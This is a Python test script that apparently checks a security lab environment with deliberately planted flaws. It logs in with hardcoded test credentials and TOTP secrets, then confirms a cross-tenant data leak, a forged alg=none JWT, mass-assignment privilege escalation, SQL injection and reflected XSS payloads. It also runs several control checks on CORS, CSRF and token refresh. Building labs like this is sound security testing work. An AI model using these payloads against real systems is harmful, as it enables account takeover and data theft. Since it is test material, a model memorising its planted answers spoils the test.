import base64, json, sys, pyotp, requests
S = requests.Session(); S.trust_env = False
API = "http://api.quayside.test"; H = {"X-Quayside-Scan": "qs-lab-7f3c9a2e"}
ok = True
def check(name, cond, detail=""):
    global ok; ok &= bool(cond); print(("PASS " if cond else "FAIL ") + name + ("" if cond else f"  [{detail}]"))
r = S.post(API + "/v1/auth/login", json={"email": "ben.ops@brightwater.test", "password": "Brightwater-Ops-26!"})
mfa = r.json()["mfa_token"]
t = S.post(API + "/v1/auth/mfa", json={"mfa_token": mfa, "code": pyotp.TOTP("FBFD5TUF5CF5TKNKWJIJ4EM3EEUN55UQ").now()}).json()
A = {"Authorization": "Bearer " + t["access_token"]}
check("api: login + mfa issues tokens through WAF", "access_token" in t and t["expires_in"] == 300)
r = S.get(API + "/v1/users/4", headers=A).json()
check("api: /v1/users/<other tenant id> leaks mfa_secret + api_key (planted)", r.get("mfa_secret") == "TOOQDSHXKRI7YKRG3EV6E2ISDWY5LKRT" and r.get("api_key"), r)
check("api: invoice of other tenant is refused (control)", S.get(API + "/v1/invoices/2001", headers=A).status_code == 404)
check("api: admin audit refused for member (control)", S.get(API + "/v1/admin/audit", headers=A).status_code == 403)
seg = lambda d: base64.urlsafe_b64encode(json.dumps(d).encode()).rstrip(b"=").decode()
none_tok = seg({"alg": "none", "typ": "JWT"}) + "." + seg({"sub": "4", "exp": 9999999999}) + "."
r = S.get(API + "/v1/me", headers={"Authorization": "Bearer " + none_tok})
check("api: alg=none token accepted as user 4 (planted)", r.status_code == 200 and r.json()["email"] == "dan.admin@kestrel.test", r.text)
r = S.patch(API + "/v1/me", headers=A, json={"role": "admin"})
check("api: mass assignment sets role=admin (planted)", r.status_code == 200 and r.json()["role"] == "admin", r.text)
check("api: ...and then admin audit opens", S.get(API + "/v1/admin/audit", headers=A).status_code == 200)
r = S.post(API + "/v1/auth/refresh", json={"refresh_token": t["refresh_token"]})
check("api: refresh works", r.status_code == 200 and "access_token" in r.json())
check("api: refresh token single-use", S.post(API + "/v1/auth/refresh", json={"refresh_token": t["refresh_token"]}).status_code == 401)
r = S.options(API + "/v1/me", headers={"Origin": "http://app.quayside.test", "Access-Control-Request-Method": "PATCH", "Access-Control-Request-Headers": "authorization,content-type"})
check("api: CORS preflight from app origin allowed", r.headers.get("Access-Control-Allow-Origin") == "http://app.quayside.test", dict(r.headers))
r = S.options(API + "/v1/me", headers={"Origin": "http://evil.example", "Access-Control-Request-Method": "GET"})
check("api: CORS refuses other origins", "Access-Control-Allow-Origin" not in r.headers)
r = S.get(API + "/v1/invoices?id=1%20UNION%20SELECT%20password_hash%20FROM%20users--", headers=A)
check("api: WAF blocks SQLi payload on API without header", r.status_code == 403, r.status_code)
# portal SQLi + XSS with header, logged in as alice
P = "http://portal.quayside.test"; s2 = requests.Session(); s2.trust_env = False; s2.headers.update(H)
import re
def csrf(html): return re.search(r'name="csrf_token" value="([^"]+)"', html).group(1)
h = s2.get(P + "/login").text; s2.post(P + "/login", data={"csrf_token": csrf(h), "email": "alice.admin@brightwater.test"})
h = s2.get(P + "/login/password").text; s2.post(P + "/login/password", data={"csrf_token": csrf(h), "password": "Brightwater-Admin-26!"})
h = s2.get(P + "/login/mfa").text; r = s2.post(P + "/login/mfa", data={"csrf_token": csrf(h), "code": pyotp.TOTP("3IQLRVIBN6PTTBRRQ5V7GFF34PUIKKHP").now()})
check("portal: scripted login works (with header)", "/dashboard" in r.url)
r = s2.get(P + "/search", params={"q": "zzz' OR 1=1--"})
check("portal: SQLi returns other tenant's invoices with header (planted)", "KS-2026-1107" in r.text, r.status_code)
r = s2.get(P + "/search", params={"q": "<script>alert(1)</script>"})
check("portal: reflected XSS with header (planted)", "<script>alert(1)</script>" in r.text)
r = s2.post(P + "/settings/password", data={"new_password": "x"})
check("portal: CSRF enforced on POST without token", r.status_code == 400)
sys.exit(0 if ok else 1)
